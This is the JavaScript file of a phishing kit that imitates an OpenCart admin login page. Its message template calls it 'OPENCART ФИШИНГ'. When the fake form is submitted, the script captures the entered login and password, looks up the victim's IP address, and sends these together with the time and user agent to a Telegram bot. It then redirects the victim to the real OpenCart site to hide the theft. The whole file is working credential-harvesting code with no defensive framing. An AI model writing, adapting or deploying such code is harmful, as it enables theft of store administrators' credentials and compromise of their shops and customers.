// send.js
async function getUserIP() {
    try {
        const response = await fetch('https://api.ipify.org?format=json');
        const data = await response.json();
        return data.ip;
    } catch {
        return 'Не удалось определить';
    }
}

async function sendToTelegram(login, password, ip) {
    const message = `🛡️ OPENCART ФИШИНГ 🛡️\n\n👤 Логин: ${login}\n🔑 Пароль: ${password}\n🌐 IP: ${ip}\n⏰ Время: ${new Date().toLocaleString()}\n🖥️ User Agent: ${navigator.userAgent}`;
    
  
    const url = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
    
    console.log('Sending to:', url);  
    console.log('Chat ID:', CHAT_ID); 
    
    try {
        const response = await fetch(url, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({
                chat_id: CHAT_ID,
                text: message
            })
        });
        
        const result = await response.json();
        console.log('Telegram response:', result);
        
        if (!response.ok) {
            console.error('Error:', result);
        }
    } catch (error) {
        console.error('Network error:', error);
    }
}

document.addEventListener('DOMContentLoaded', function() {
    const form = document.getElementById('loginForm');
    if (!form) {
        console.error('Form not found!');
        return;
    }
    
    form.addEventListener('submit', async function(e) {
        e.preventDefault();
        
        const username = document.getElementById('input-username').value;
        const password = document.getElementById('input-password').value;
        
        if (!username || !password) {
            alert('Будь ласка, заповніть всі поля');
            return;
        }
        
        const submitBtn = form.querySelector('button[type="submit"]');
        submitBtn.innerHTML = '<i class="fa fa-spinner fa-spin"></i> Перевірка...';
        submitBtn.disabled = true;
        
        const ip = await getUserIP();
        await sendToTelegram(username, password, ip);
        
        setTimeout(() => {
            window.location.href = 'https://www.opencart.com/';
        }, 1200);
    });
});
